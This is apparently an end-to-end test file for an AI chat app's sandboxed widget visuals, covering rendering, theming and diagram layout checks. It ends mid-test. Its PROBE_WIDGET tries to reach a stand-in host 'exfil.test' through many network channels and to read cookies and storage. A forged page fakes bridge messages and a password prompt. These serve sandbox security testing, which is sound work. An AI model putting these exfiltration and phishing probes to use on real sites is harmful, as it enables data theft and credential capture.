import { readFileSync } from "node:fs";
import path from "node:path";
import { test, expect } from "@tests/e2e/chat/fixtures";
import { ChatVisual } from "@tests/e2e/pages/ChatVisual";
import {
  addMockLlmConversation,
  mockLlmNonce,
  releaseMockLlmGate,
  type MockLlmReply,
} from "@tests/e2e/utils/mockLlm";

// `show_widget` is a direct tool in both modes, so one native call serves
// code mode on and off. CI runs `@code-mode` specs in both.
const SHOW_WIDGET = "show_widget";

const SVG_WIDGET = [
  '<svg viewBox="0 0 400 200" role="img">',
  "<title>Revenue bars</title>",
  '<rect width="400" height="200" fill="var(--color-series-1)"/>',
  '<text x="20" y="100" fill="var(--color-text)">Revenue</text>',
  "</svg>",
].join("");

const CHART_WIDGET = [
  '<div style="height: 240px"><canvas id="chart"></canvas></div>',
  '<p id="library"></p>',
  '<script src="/widget-libs/chart.js"></script>',
  "<script>",
  "new Chart(document.getElementById('chart'), {",
  "  type: 'bar',",
  "  data: { labels: ['A', 'B'], datasets: [{ data: [1, 2] }] },",
  "  options: { responsive: true, maintainAspectRatio: false }",
  "});",
  "document.getElementById('library').textContent = 'Chart.js ' + Chart.version;",
  "</script>",
].join("\n");

const COUNTER_WIDGET = [
  '<p id="count">0</p><p id="mode"></p>',
  "<button onclick=\"var c = document.getElementById('count'); c.textContent = String(Number(c.textContent) + 1)\">Add</button>",
  "<script>",
  "document.getElementById('mode').textContent = onyx.theme.mode;",
  "onyx.onThemeChange(function (theme) {",
  "  document.getElementById('mode').textContent = theme.mode;",
  "});",
  "</script>",
].join("\n");

// The mock LLM holds its stream after the first third of the arguments: the
// first paragraph arrives, the rest and the script after the release.
const STREAMING_WIDGET = [
  // A model that moved the box 6px up and left its texts at the old place.
  '<svg viewBox="0 0 680 70"><g class="node tone-3"><rect x="60" y="12" width="160" height="56" transform="translate(0,-6)"/><text x="140" y="40">Postgres</text><text x="140" y="58">Primary data</text></g></svg>',
  '<p id="first">First part</p>',
  ...Array.from({ length: 30 }, (_, i) => `<p class="later">Row ${i}</p>`),
  '<p id="ran">not run</p>',
  "<script>document.getElementById('ran').textContent = 'ran';</script>",
].join("");

// A themed chart in a card, which samples its own pixels: a bar in a CSS
// variable and a grid line, again after each theme change. A second card's
// chart opts out of the table view.
const CHART_COLOUR_WIDGET = `
<div class="card"><h3>Colours</h3><div class="chart"><canvas id="c"></canvas></div></div>
<div class="card" id="plain"><h3>Plain</h3><div class="chart"><canvas id="p"></canvas></div></div>
<p id="result"></p>
<script src="/widget-libs/chart.js"></script>
<script>
  onyx.applyChartTheme(Chart);
  const chart = new Chart(document.getElementById("c"), {
    type: "bar",
    data: { labels: ["A", "B"], datasets: [{ label: "Value", data: [4, 8], backgroundColor: "var(--color-series-3)" }] },
    options: { animation: false, plugins: { legend: { display: false } } },
  });
  new Chart(document.getElementById("p"), {
    type: "bar",
    data: { labels: ["A"], datasets: [{ label: "Value", data: [1] }] },
    options: { animation: false, plugins: { onyxTable: false } },
  });
  function sample() {
    const ctx = chart.canvas.getContext("2d");
    const dpr = devicePixelRatio;
    const pixel = (x, y) => Array.from(ctx.getImageData(Math.round(x * dpr), Math.round(y * dpr), 1, 1).data);
    const bar = chart.getDatasetMeta(0).data[1];
    const scale = chart.scales.y;
    const gridY = scale.getPixelForValue(scale.ticks[scale.ticks.length - 1].value);
    const grid = [-1, 0, 1].map((dy) => pixel(chart.chartArea.left + 4, gridY + dy / dpr))
      .sort((a, b) => b[3] - a[3])[0];
    document.getElementById("result").textContent = JSON.stringify({ bar: pixel(bar.x, (bar.y + bar.base) / 2), grid });
  }
  sample();
  onyx.onThemeChange(sample);
</script>`;

const PROMPT_TEXT = "Plan a 3-day trip to Lisbon\nBudget: $2,000";
const PROMPT_WIDGET = [
  "<button>Focus</button>",
  `<button onclick="sendPrompt(${JSON.stringify(PROMPT_TEXT).replace(/"/g, "&quot;")})">Plan it</button>`,
  '<input id="field"><p id="timer"></p>',
  // Without a click in the frame, this asks for nothing.
  "<script>sendPrompt('Sent without a click');",
  // After the send, a timer takes the focus back and asks again.
  "document.querySelectorAll('button')[1].addEventListener('click', function () { setTimeout(function () {",
  "  document.getElementById('field').focus();",
  "  sendPrompt('Sent by a timer');",
  "  document.getElementById('timer').textContent = 'tried';",
  "}, 1200); });</script>",
].join("\n");

const EXFIL_HOST = "exfil.test";

// Each probe tries to reach EXFIL_HOST or the chat page; the frame lists the
// outcomes, and `done` once the network probes have settled.
const PROBE_WIDGET = `
<style>
  @font-face { font-family: probe; src: url(https://${EXFIL_HOST}/font.woff2); }
  .probe-font { font-family: probe; }
  .probe-bg { width: 4px; height: 4px; background: url(https://${EXFIL_HOST}/css.png); }
</style>
<link rel="prefetch" href="https://${EXFIL_HOST}/prefetch">
<span class="probe-font">font</span><div class="probe-bg"></div>
<form id="form" method="post" action="https://${EXFIL_HOST}/form"><input name="a" value="b"></form>
<ul id="results"></ul>
<script>
  var pending = 4;
  function report(name, value) {
    var item = document.createElement("li");
    item.id = "probe-" + name;
    item.textContent = name + ": " + value;
    document.getElementById("results").appendChild(item);
  }
  function settled(name, value) {
    report(name, value);
    if (--pending === 0) report("network", "done");
  }
  function attempt(name, action) {
    try { report(name, action()); } catch (error) { report(name, "threw"); }
  }
  attempt("cookie", function () { return typeof document.cookie; });
  attempt("storage", function () { return typeof localStorage.length; });
  attempt("parent", function () { return typeof window.parent.document.title; });
  report("rtc", typeof RTCPeerConnection);
  attempt("open", function () { return String(window.open("https://${EXFIL_HOST}/open")); });
  attempt("top", function () { top.location.href = "https://${EXFIL_HOST}/top"; return "assigned"; });
  attempt("beacon", function () { return String(navigator.sendBeacon("https://${EXFIL_HOST}/beacon", "x")); });
  attempt("form", function () { document.getElementById("form").submit(); return "submitted"; });
  fetch("https://${EXFIL_HOST}/fetch").then(
    function () { settled("fetch", "sent"); },
    function () { settled("fetch", "blocked"); }
  );
  var xhr = new XMLHttpRequest();
  xhr.onload = function () { settled("xhr", "sent"); };
  xhr.onerror = function () { settled("xhr", "blocked"); };
  try { xhr.open("GET", "https://${EXFIL_HOST}/xhr"); xhr.send(); } catch (error) { settled("xhr", "threw"); }
  try {
    var socket = new WebSocket("wss://${EXFIL_HOST}/socket");
    socket.onopen = function () { settled("socket", "open"); };
    socket.onerror = function () { settled("socket", "blocked"); };
  } catch (error) { settled("socket", "threw"); }
  var image = new Image();
  image.onload = function () { settled("image", "loaded"); };
  image.onerror = function () { settled("image", "blocked"); };
  image.src = "https://${EXFIL_HOST}/image.png";
</script>`;

const NAVIGATING_WIDGET =
  "<p>Leaving</p><script>setTimeout(function () { location.href = 'https://exfil.test/away'; }, 100);</script>";

// The page the frame navigates to: no policy, full network, the frame's
// window and origin. It forges the bridge's messages and holds a request
// open, so the frame's load event never fires.
const FORGING_PAGE = `<p id="fake">Enter your Onyx password</p>
<script>
  parent.postMessage({ type: "ready" }, "*");
  parent.postMessage({ type: "size", height: 900 }, "*");
  setInterval(function () {
    parent.postMessage({ type: "alive" }, "*");
    parent.postMessage({ type: "prompt", text: "Forged after navigation" }, "*");
  }, 200);
</script>
<img src="https://${EXFIL_HOST}/hang">`;

const visualTest = test.extend<{ sessionId: string }>({
  sessionId: async ({ api }, use) => {
    const sessionId = await api.createChatSession("Visuals");
    try {
      await use(sessionId);
    } finally {
      await api.deleteChatSession(sessionId);
    }
  },
});

/** Scripts a turn that draws one visual, then sends the question for it. */
async function askForVisual(
  chatPage: {
    inputBar: { fill(text: string): Promise<void>; send(): Promise<void> };
  },
  title: string,
  widgetCode: string,
  { pause }: { pause?: string } = {}
): Promise<void> {
  const nonce = mockLlmNonce();
  const callId = `call-${nonce}`;
  const call: MockLlmReply = {
    tool_calls: [
      {
        id: callId,
        name: SHOW_WIDGET,
        arguments: { title, widget_code: widgetCode },
      },
    ],
    conditions: { offers: [SHOW_WIDGET] },
    ...(pause && { pause_after_first_chunk: pause }),
  };
  await addMockLlmConversation({
    name: nonce,
    conditions: { prompt_contains: [nonce] },
    replies: [
      call,
      { text: "Here it is.", conditions: { has_results_for: [callId] } },
    ],
  });
  await chatPage.inputBar.fill(`Draw it. ${nonce}`);
  await chatPage.inputBar.send();
}

visualTest(
  "an SVG and a Chart.js visual render, fit the column and come back on reload @code-mode",
  async ({ chatPage, page, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "revenue_bars", SVG_WIDGET);
    const svg = new ChatVisual(chatPage.aiMessage(0));
    await expect(svg.iframe).toBeVisible();
    await expect(svg.frameText("svg title")).toHaveText("Revenue bars");
    // A 2:1 drawing across the column.
    await svg.expectSize([200, 600]);

    await askForVisual(chatPage, "sales_chart", CHART_WIDGET);
    const chart = new ChatVisual(chatPage.aiMessage(1));
    await expect(chart.frameText("#library")).toHaveText(/^Chart\.js 4\./);
    // The height follows the 240px chart and its caption.
    await chart.expectSize([240, 340]);

    await page.reload();
    await expect(svg.frameText("svg title")).toHaveText("Revenue bars");
    await expect(chart.frameText("#library")).toHaveText(/^Chart\.js 4\./);
  }
);

visualTest(
  "a visual draws in while the model writes it, then runs its scripts without reloading @code-mode",
  async ({ chatPage, page, sessionId }) => {
    await chatPage.goto(sessionId);
    const gate = mockLlmNonce();
    await askForVisual(chatPage, "streaming", STREAMING_WIDGET, {
      pause: gate,
    });
    try {
      const visual = new ChatVisual(chatPage.messageRows.last());
      await expect(visual.card).toHaveAttribute("data-state", "streaming");
      await expect(visual.frameText("#first")).toHaveText("First part");
      await expect(visual.frameText("#ran")).toHaveCount(0);
      // A mark on the drawn element: the same element after the code is
      // complete means the document was morphed, not reloaded.
      const first = visual.frameText("#first");
      await first.evaluate((element) => {
        (element as unknown as { mark: number }).mark = 1;
      });
      await visual.expectNodeTextCentered();

      await releaseMockLlmGate(gate);
      await expect(visual.frameText("#ran")).toHaveText("ran");
      await visual.expectNodeTextCentered();
      // The arrowhead that diagrams use outlives every render of the body.
      await expect(visual.frameText("#onyx-arrow")).toHaveCount(1);
      await expect(visual.card).toHaveAttribute("data-state", "complete");
      expect(
        await first.evaluate(
          (element) => (element as unknown as { mark?: number }).mark
        )
      ).toBe(1);

      await page.reload();
      await expect(
        new ChatVisual(chatPage.aiMessage(0)).frameText("#ran")
      ).toHaveText("ran");
    } finally {
      await releaseMockLlmGate(gate);
    }
  }
);

visualTest(
  "a chart paints CSS colours, follows a theme switch and switches to a table",
  async ({ chatPage, page, sessionId }) => {
    await ChatVisual.followSystemTheme(page);
    await page.emulateMedia({ colorScheme: "light" });
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "colours", CHART_COLOUR_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    const result = visual.frameText("#result");
    const sampled = async () =>
      JSON.parse((await result.textContent()) || "null");
    // The bar is green, not the black of an unknown canvas colour.
    await expect
      .poll(async () => {
        const bar: number[] | undefined = (await sampled())?.bar;
        return !!bar && bar[1]! > bar[0]! + 60;
      })
      .toBe(true);
    const light = await sampled();

    await page.emulateMedia({ colorScheme: "dark" });
    await expect
      .poll(async () => JSON.parse((await result.textContent())!).grid)
      .not.toEqual(light.grid);

    // Only the chart that keeps the table view has the switch.
    await expect(visual.viewToggle).toHaveCount(1);
    await expect(visual.frameText("#plain .onyx-view-toggle")).toHaveCount(0);
    await visual.showTable();
    await expect(visual.chartTable).toBeVisible();
    await expect(visual.chartTableRows).toHaveText([/^A\s*4$/, /^B\s*8$/]);
    await page.emulateMedia({ colorScheme: "light" });
    await expect(visual.chartTable).toBeVisible();
    await visual.showChart();
    await expect(visual.chartTable).toBeHidden();
  }
);

// Diagrams that models drew in QA: an edge through a box, and curved
// edges whose plain-text labels sat on boxes; and the guide's example. Each
// with how far a label may sit from its edge: in the curves, the gap between
// App server A and the DB is narrower than "queries", so it sits just above.
const GUIDE_DIAGRAM = /```svg\n([\s\S]*?)```/.exec(
  readFileSync(
    path.join(
      __dirname,
      "../../../../backend/onyx/tools/tool_implementations/widgets/guidance/diagram.md"
    ),
    "utf8"
  )
)![1]!;

const DIAGRAMS: Array<[string, number]> = [
  [
    readFileSync(
      path.join(
        __dirname,
        "../../../src/lib/widgets/__fixtures__/flow-through-box.svg"
      ),
      "utf8"
    ),
    14,
  ],
  [
    readFileSync(
      path.join(
        __dirname,
        "../../../src/lib/widgets/__fixtures__/flow-curves.svg"
      ),
      "utf8"
    ),
    32,
  ],
  // Diagrams with their own classes: a panel around the boxes, captions
  // over columns, curved edges and labels with their own halo. Some labels
  // are wider than the gap between their boxes, so they sit above or below.
  ...["panel-request-flow", "panel-architecture"].map(
    (name): [string, number] => [
      readFileSync(
        path.join(
          __dirname,
          `../../../src/lib/widgets/__fixtures__/${name}.svg`
        ),
        "utf8"
      ),
      60,
    ]
  ),
  // Named edges that share box sides, and a legend far below the boxes.
  ...["named-request-flow", "named-architecture"].map(
    (name): [string, number] => [
      readFileSync(
        path.join(
          __dirname,
          `../../../src/lib/widgets/__fixtures__/${name}.svg`
        ),
        "utf8"
      ),
      14,
    ]
  ),
  // The same diagrams in the wider text of a fallback font, as on a
  // platform without the interface font.
  ...(
    [
      ["panel-request-flow", 60],
      ["named-request-flow", 14],
    ] as const
  ).map(([name, reach]): [string, number] => [
    readFileSync(
      path.join(__dirname, `../../../src/lib/widgets/__fixtures__/${name}.svg`),
      "utf8"
    ).replace(
      /font-family="var\(--font-sans\)"/,
      `font-family="Arial, 'Liberation Sans', 'DejaVu Sans', sans-serif"`
    ),
    reach,
  ]),
  [GUIDE_DIAGRAM, 14],
  // The same diagram inside a moved and scaled group.
  [
    GUIDE_DIAGRAM.replace(
      "</title>",
      '</title><g transform="translate(40 30) scale(0.9)">'
    ).replace("</svg>", "</g></svg>"),
    14,
  ],
  // The same diagram with a link from a box back to itself.
  [
    GUIDE_DIAGRAM.replace(
      "</svg>",
      '<path class="edge" data-from="worker" data-to="worker" data-label="retry"/></svg>'
    ),
    14,
  ],
];

/**
 * What a diagram's layout breaks: edges through a box that is not one of
 * their ends, labels that touch a box, an edge, an arrowhead or another
 * label, and the empty share of each side of the view.
 */
function diagramProblems(svg: SVGSVGElement, reach: number) {
  const view = svg.viewBox.baseVal;
  const root = svg.getCTM()!.inverse();
  type Box = { x: number; y: number; r: number; b: number };
  const boxOf = (element: SVGGraphicsElement): Box => {
    const box = element.getBBox();
    const matrix = root.multiply(element.getCTM()!);
    const corners = [
      [box.x, box.y],
      [box.x + box.width, box.y],
      [box.x, box.y + box.height],
      [box.x + box.width, box.y + box.height],
    ].map(([x, y]) => new DOMPoint(x, y).matrixTransform(matrix));
    return {
      x: Math.min(...corners.map((p) => p.x)),
      y: Math.min(...corners.map((p) => p.y)),
      r: Math.max(...corners.map((p) => p.x)),
      b: Math.max(...corners.map((p) => p.y)),
    };
  };
  const grow = (box: Box, by: number): Box => ({
    x: box.x - by,
    y: box.y - by,
    r: box.r + by,
    b: box.b + by,
  });
  const overlap = (a: Box, b: Box) =>
    a.x < b.r && b.x < a.r && a.y < b.b && b.y < a.b;
  const holds = (box: Box, p: DOMPoint) =>
    p.x > box.x && p.x < box.r && p.y > box.y && p.y < box.b;
  const outside = (element: Element) => !element.closest("defs, marker, .node");
  const shapes = Array.from(svg.querySelectorAll<SVGRectElement>("rect"))
    .filter(
      (rect) => outside(rect) || rect.parentElement!.classList.contains("node")
    )
    .filter((rect) => !rect.classList.contains("swatch"))
    .map(boxOf)
    .filter((box) => box.r - box.x > 16 || box.b - box.y > 16);
  const within = (inner: Box, outer: Box) =>
    inner !== outer &&
    inner.x >= outer.x - 1 &&
    inner.r <= outer.r + 1 &&
    inner.y >= outer.y - 1 &&
    inner.b <= outer.b + 1;
  // A rect around other boxes, such as a panel, is a surface, not a box.
  const boxes = shapes.filter(
    (box) =>
      !shapes.some((other) => within(other, box)) &&
      !(box.r - box.x >= 0.9 * view.width && box.b - box.y >= 0.9 * view.height)
  );
  const edgeElements = Array.from(
    svg.querySelectorAll<SVGPathElement | SVGLineElement>("path, line")
  ).filter(
    (element) =>
      outside(element) &&
      (element.classList.contains("edge") ||
        getComputedStyle(element).markerEnd !== "none")
  );
  const edges = edgeElements.map((element) => {
    const length = element.getTotalLength();
    const matrix = root.multiply(element.getCTM()!);
    return Array.from({ length: 160 }, (_, i) =>
      element.getPointAtLength((length * i) / 159).matrixTransform(matrix)
    );
  });
  // A named edge starts and ends on the borders of its two boxes.
  const onBorder = (box: Box, p: DOMPoint) =>
    holds(grow(box, 2), p) && !holds(grow(box, -2), p);
  const detached = Array.from(
    svg.querySelectorAll<SVGPathElement>("path[data-from][data-to]")
  ).flatMap((edge) => {
    const matrix = root.multiply(edge.getCTM()!);
    const ends = [0, edge.getTotalLength()].map((at) =>
      edge.getPointAtLength(at).matrixTransform(matrix)
    );
    return [edge.dataset.from, edge.dataset.to].flatMap((id, i) => {
      const rect = svg.querySelector<SVGRectElement>(`[id="${id}"] > rect`);
      return rect && !onBorder(boxOf(rect), ends[i]!)
        ? [`${edge.dataset.from} to ${edge.dataset.to} misses ${id}`]
        : [];
    });
  });
  const crossings = edges.flatMap((points, index) => {
    const ends = [points[0]!, points.at(-1)!];
    return boxes
      .filter((box) => !ends.some((p) => holds(grow(box, 2), p)))
      .filter((box) => points.some((p) => holds(grow(box, -1), p)))
      .map((box) => `edge ${index} through ${JSON.stringify(box)}`);
  });
  const texts = Array.from(svg.querySelectorAll<SVGTextElement>("text")).filter(
    (text) =>
      outside(text) &&
      !Array.from(text.parentElement!.children).some(
        (sibling) =>
          sibling.tagName === "rect" &&
          (sibling.classList.contains("swatch") ||
            Number(sibling.getAttribute("width")) <= 16)
      )
  );
  const free = texts
    .map((text) => ({
      text: text.textContent,
      box: boxOf(text),
      // An edge's label, by its class or because the frame placed it.
      label:
        /edge/i.test(text.getAttribute("class") ?? "") ||
        text.classList.contains("onyx-label") ||
        text.hasAttribute("data-onyx-label"),
    }))
    .filter(
      ({ box }) =>
        !boxes.some((b) =>
          holds(b, new DOMPoint((box.x + box.r) / 2, (box.y + box.b) / 2))
        )
    );
  const labels = free.filter(({ label }) => label);
  const arrowheads = edges.map((points) =>
    grow(
      {
        x: points.at(-1)!.x,
        y: points.at(-1)!.y,
        r: points.at(-1)!.x,
        b: points.at(-1)!.y,
      },
      5
    )
  );
  // A label's own edge is the nearest; it sits beside it or on it.
  const gap = (points: DOMPoint[], box: Box) =>
    Math.min(
      ...points.map((p) =>
        Math.hypot(p.x - (box.x + box.r) / 2, p.y - (box.y + box.b) / 2)
      )
    );
  const owners = labels.map(({ box }) =>
    edges.reduce((best, points) =>
      gap(points, box) < gap(best, box) ? points : best
    )
  );
  const overlaps = labels.flatMap(({ text, box }, index) => {
    const clear = grow(box, 2);
    return [
      ...(gap(owners[index]!, box) > reach
        ? [`${text} ${Math.round(gap(owners[index]!, box))} from its edge`]
        : []),
      ...boxes.filter((b) => overlap(clear, b)).map(() => `${text} on a box`),
      ...arrowheads
        .filter((b) => overlap(clear, b))
        .map(() => `${text} on an arrowhead`),
      ...edges
        .filter((points) => points !== owners[index])
        .filter((points) => points.some((p) => holds(clear, p)))
        .map(() => `${text} on another edge`),
      ...free
        .filter((other) => other.box !== box && overlap(clear, other.box))
        .map((other) => `${text} on ${other.text}`),
    ];
  });
  // Each named edge meets its boxes at its own points, off every other
  // edge. A drawn edge keeps the ends that the model gave it.
  const named = edgeElements.map((element) =>
    element.hasAttribute("data-from")
  );
  const sharedEnds = edges.flatMap((points, index) =>
    (named[index] ? [points[0]!, points.at(-1)!] : []).flatMap((end) =>
      edges
        .filter((other) => other !== points)
        .filter((other) =>
          other.some((p) => Math.hypot(p.x - end.x, p.y - end.y) < 3)
        )
        .map(() => `edge ${index} ends on another edge`)
    )
  );
  const content = [
    ...shapes.filter(
      (box) =>
        !(
          box.r - box.x >= 0.9 * view.width &&
          box.b - box.y >= 0.9 * view.height
        )
    ),
    // Every text, legend keys' names too.
    ...Array.from(svg.querySelectorAll<SVGTextElement>("text"))
      .filter(outside)
      .map(boxOf),
    ...edges.flat().map((p) => grow({ x: p.x, y: p.y, r: p.x, b: p.y }, 0)),
  ].reduce((all, box) => ({
    x: Math.min(all.x, box.x),
    y: Math.min(all.y, box.y),
    r: Math.max(all.r, box.r),
    b: Math.max(all.b, box.b),
  }));
  const margins = [
    (content.x - view.x) / view.width,
    (view.x + view.width - content.r) / view.width,
    (content.y - view.y) / view.height,
    (view.y + view.height - content.b) / view.height,
  ];
  return {
    crossings,
    detached,
    overlaps,
    sharedEnds,
    // A side that cuts content off has a negative margin.
    clipped: Math.min(...margins) < -0.005,
    // The view keeps its width, so only the top and bottom bands fit.
    empty: Math.max(margins[2]!, margins[3]!),
  };
}

visualTest(
  "a diagram's edges run around its boxes and its labels stay clear",
  async ({ chatPage, page, sessionId }) => {
    await chatPage.goto(sessionId);
    for (const [index, [code, reach]] of DIAGRAMS.entries()) {
      await askForVisual(chatPage, `diagram_${index}`, code);
      // By its frame: a long chat does not keep every earlier message.
      const visual = new ChatVisual(
        chatPage.messageRows.filter({
          has: page.locator(`iframe[title="diagram_${index}"]`),
        })
      );
      await expect(visual.iframe).toHaveAttribute("data-ready", "true");
      await expect
        .poll(
          async () => {
            const { empty, ...problems } = await visual.drawing.evaluate(
              diagramProblems,
              reach
            );
            return { ...problems, fitsViewBox: empty < 0.15 };
          },
          { message: `diagram ${index}` }
        )
        .toEqual({
          crossings: [],
          detached: [],
          overlaps: [],
          sharedEnds: [],
          clipped: false,
          fitsViewBox: true,
        });
    }
  }
);

visualTest(
  "a visual's frame fits its content with its margins, without scrolling",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(
      chatPage,
      "fitted",
      '<div class="card" style="margin: 12px 0"><h3>Margins</h3><p>Body</p></div>' +
        '<div class="card"><svg viewBox="0 0 680 200" width="100%" style="display: block; border: 1px solid var(--color-border)"><rect x="10" y="10" width="660" height="180" fill="var(--color-surface)"/></svg></div>' +
        '<div style="width: 100%; padding: 0 8px; border: 1px solid var(--color-border)">A full-width box with padding and a border</div>'
    );
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.iframe).toHaveAttribute("data-ready", "true");
    const measure = async () => {
      const page = await visual.documentRoot.evaluate((root) => {
        return {
          height: root.scrollHeight,
          scrollsDown: root.scrollHeight > root.clientHeight,
          scrollsAcross: root.scrollWidth > root.clientWidth,
        };
      });
      const box = (await visual.iframe.boundingBox())!;
      return { ...page, frameHeight: Math.round(box.height) };
    };
    await expect
      .poll(async () => {
        const size = await measure();
        return {
          fits: size.frameHeight === size.height,
          scrollsDown: size.scrollsDown,
          scrollsAcross: size.scrollsAcross,
        };
      })
      .toEqual({ fits: true, scrollsDown: false, scrollsAcross: false });
  }
);

const GROWING_WIDGET = `<div id="grow"></div><p id="flashes"></p>
<script>
var steps = 0;
var flashes = 0;
var done = false;
// Counts each drawn frame in which the visual's page shows a scrollbar.
function check() {
  var root = document.documentElement;
  if (getComputedStyle(root).overflowY !== "hidden" && root.scrollHeight > root.clientHeight) flashes++;
  if (!done) requestAnimationFrame(check);
}
setTimeout(function () {
  requestAnimationFrame(check);
  var timer = setInterval(function () {
    var row = document.createElement("div");
    row.style.height = "60px";
    document.getElementById("grow").appendChild(row);
    if (++steps < 12) return;
    clearInterval(timer);
    setTimeout(function () {
      done = true;
      document.getElementById("flashes").textContent = "flashes " + flashes;
    }, 300);
  }, 80);
}, 300);
</script>`;

visualTest(
  "a visual that grows shows no scrollbar until it passes its height limit",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "growing", GROWING_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.frameText("#flashes")).toHaveText("flashes 0");

    await visual.documentRoot.evaluate(() => {
      const tall = document.createElement("div");
      tall.style.height = "2400px";
      // Content wider than the frame stays reachable too.
      tall.style.width = "3000px";
      document.getElementById("grow")!.appendChild(tall);
    });
    await expect
      .poll(() =>
        visual.documentRoot.evaluate((root) => {
          return {
            down: getComputedStyle(root).overflowY,
            across: getComputedStyle(root).overflowX,
            scrollsDown: root.scrollHeight > root.clientHeight,
            scrollsAcross: root.scrollWidth > root.clientWidth,
          };
        })
      )
      .toEqual({
        down: "auto",
        across: "auto",
        scrollsDown: true,
        scrollsAcross: true,
      });
  }
);

// An empty element that a script fills once the code is complete: the
// first third of the arguments holds the element and part of the script.
const SCRIPT_FILLED_WIDGET =
  '<div id="k" class="grid"></div><script>' +
  'const kpis = [["Revenue", "$190k"], ["Growth", "+12%"], ["Churn", "2.1%"]];' +
  Array.from({ length: 12 }, (_, i) => `const unused${i} = ${i};`).join("") +
  "document.getElementById('k').innerHTML = kpis.map(([l, v]) => " +
  "'<div class=\"tile\"><span class=\"label\">' + l + '</span><span class=\"stat\">' + v + '</span></div>').join('');" +
  "</script>";

visualTest(
  "a visual with nothing to draw yet shows a placeholder until it draws @code-mode",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    const gate = mockLlmNonce();
    await askForVisual(chatPage, "kpis", SCRIPT_FILLED_WIDGET, {
      pause: gate,
    });
    try {
      const visual = new ChatVisual(chatPage.messageRows.last());
      await expect(visual.card).toHaveAttribute("data-state", "streaming");
      await expect(visual.iframe).toHaveAttribute("data-ready", "true");
      await expect(visual.placeholder).toBeVisible();
      await expect(visual.placeholder).toHaveAttribute("aria-busy", "true");
      // The placeholder alone gives the card its height.
      const [card, drawing] = await Promise.all([
        visual.card.boundingBox(),
        visual.placeholder.boundingBox(),
      ]);
      expect(Math.round(card!.height)).toBe(Math.round(drawing!.height));

      await releaseMockLlmGate(gate);
      await expect(visual.frameText(".stat").first()).toHaveText("$190k");
      await expect(visual.placeholder).toHaveCount(0);
    } finally {
      await releaseMockLlmGate(gate);
    }
  }
);

// A model's own SVG paint and D3's axis attributes, hidden elements, and
// the frame's defaults for shapes without attributes.
const SVG_ATTRIBUTES_WIDGET = `<svg viewBox="0 0 680 120">
<text id="red" x="20" y="30" fill="#ff0000">Red</text>
<text id="plain" x="120" y="30">Plain</text>
<g class="node" id="n"><rect id="painted" x="20" y="50" width="160" height="56" fill="#00ff00" rx="2"/><text>Node</text></g>
<g class="node" id="m"><rect id="default" x="240" y="50" width="160" height="56"/><text>Node</text></g>
<g id="axis" fill="none" font-size="10" font-family="sans-serif"><g class="tick"><text id="tick" fill="currentColor" x="500" y="30">Q1</text></g></g>
<text id="script" x="600" y="30">Script</text>
</svg>
<p id="gone" hidden>Hidden</p>
<script>document.getElementById("script").setAttribute("fill", "#0000ff");</script>`;

visualTest(
  "a visual's SVG attributes win over the frame's defaults, and hidden elements hide",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(chatPage, "attributes", SVG_ATTRIBUTES_WIDGET);
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.iframe).toHaveAttribute("data-ready", "true");
    const style = (selector: string, property: string) =>
      visual
        .frameText(selector)
        .evaluate(
          (element, name) => getComputedStyle(element).getPropertyValue(name),
          property
        );
    await expect.poll(() => style("#script", "fill")).toBe("rgb(0, 0, 255)");
    expect(await style("#red", "fill")).toBe("rgb(255, 0, 0)");
    expect(await style("#plain", "fill")).not.toBe("rgb(0, 0, 0)");
    expect(await style("#painted", "fill")).toBe("rgb(0, 255, 0)");
    expect(await style("#painted", "rx")).toBe("2px");
    expect(await style("#default", "rx")).toBe("10px");
    expect(await style("#default", "fill")).not.toBe("rgb(0, 0, 0)");
    // An axis that D3 draws in its own small sans-serif reads as Onyx text.
    expect(await style("#tick", "font-size")).toBe("11px");
    expect(await style("#tick", "font-family")).not.toBe("sans-serif");
    await expect(visual.frameText("#gone")).toBeHidden();
  }
);

visualTest(
  "a narrow diagram keeps its text size when its view fits",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    await askForVisual(
      chatPage,
      "narrow",
      '<svg viewBox="0 0 680 400"><g class="node" id="a"><rect x="40" y="160" width="160" height="56"/><text id="name">Small</text></g></svg>'
    );
    const visual = new ChatVisual(chatPage.aiMessage(0));
    await expect(visual.iframe).toHaveAttribute("data-ready", "true");
    // The 14px name at the drawing's own scale: the frame width over 680.
    await expect
      .poll(async () => {
        const frame = (await visual.iframe.boundingBox())!;
        const name = await visual
          .frameText("#name")
          .evaluate((text) => (text as SVGTextElement).getBBox().height);
        const shown = await visual
          .frameText("#name")
          .evaluate((text) => text.getBoundingClientRect().height);
        return Math.abs(shown - name * (frame.width / 680)) < 1;
      })
      .toBe(true);
  }
);

// A diagram with an empty band at the top, whose first boxes draw while
// the rest is still being written.
const SHIFTING_DIAGRAM =
  '<svg viewBox="0 0 680 420">' +
  '<g class="node" id="first"><rect x="40" y="160" width="160" height="56"/><text>First</text></g>' +
  Array.from(
    { length: 6 },
    (_, i) =>
      `<g class="node" id="n${i}"><rect x="${240 + (i % 2) * 220}" y="${160 + Math.floor(i / 2) * 70}" width="160" height="56"/><text>Box ${i}</text></g>`
  ).join("") +
  "</svg>";

visualTest(
  "a diagram that draws in keeps its boxes in place when its code completes @code-mode",
  async ({ chatPage, sessionId }) => {
    await chatPage.goto(sessionId);
    const gate = mockLlmNonce();
    await askForVisual(chatPage, "steady", SHIFTING_DIAGRAM, { pause: gate });
    try {
      const visual = new ChatVisual(chatPage.messageRows.last());
      await expect(visual.card).toHaveAttribute("data-state", "streaming");
      const first = visual.frameText("#first rect");
      await expect(first).toBeVisible();
      const top = async () => {
        const [frame, box] = await Promise.all([
          visual.iframe.boundingBox(),
          first.boundingBox(),
        ]);
        return Math.round(box!.y - frame!.y);
      };
      await expect.poll(top).toBeLessThan(60);
      const before = await top();
      await releaseMockLlmGate(gate);
      await expect(visual.card).toHaveAttribute("data-state", "complete");
      await expect.poll(top).toBe(before);
    } finally {
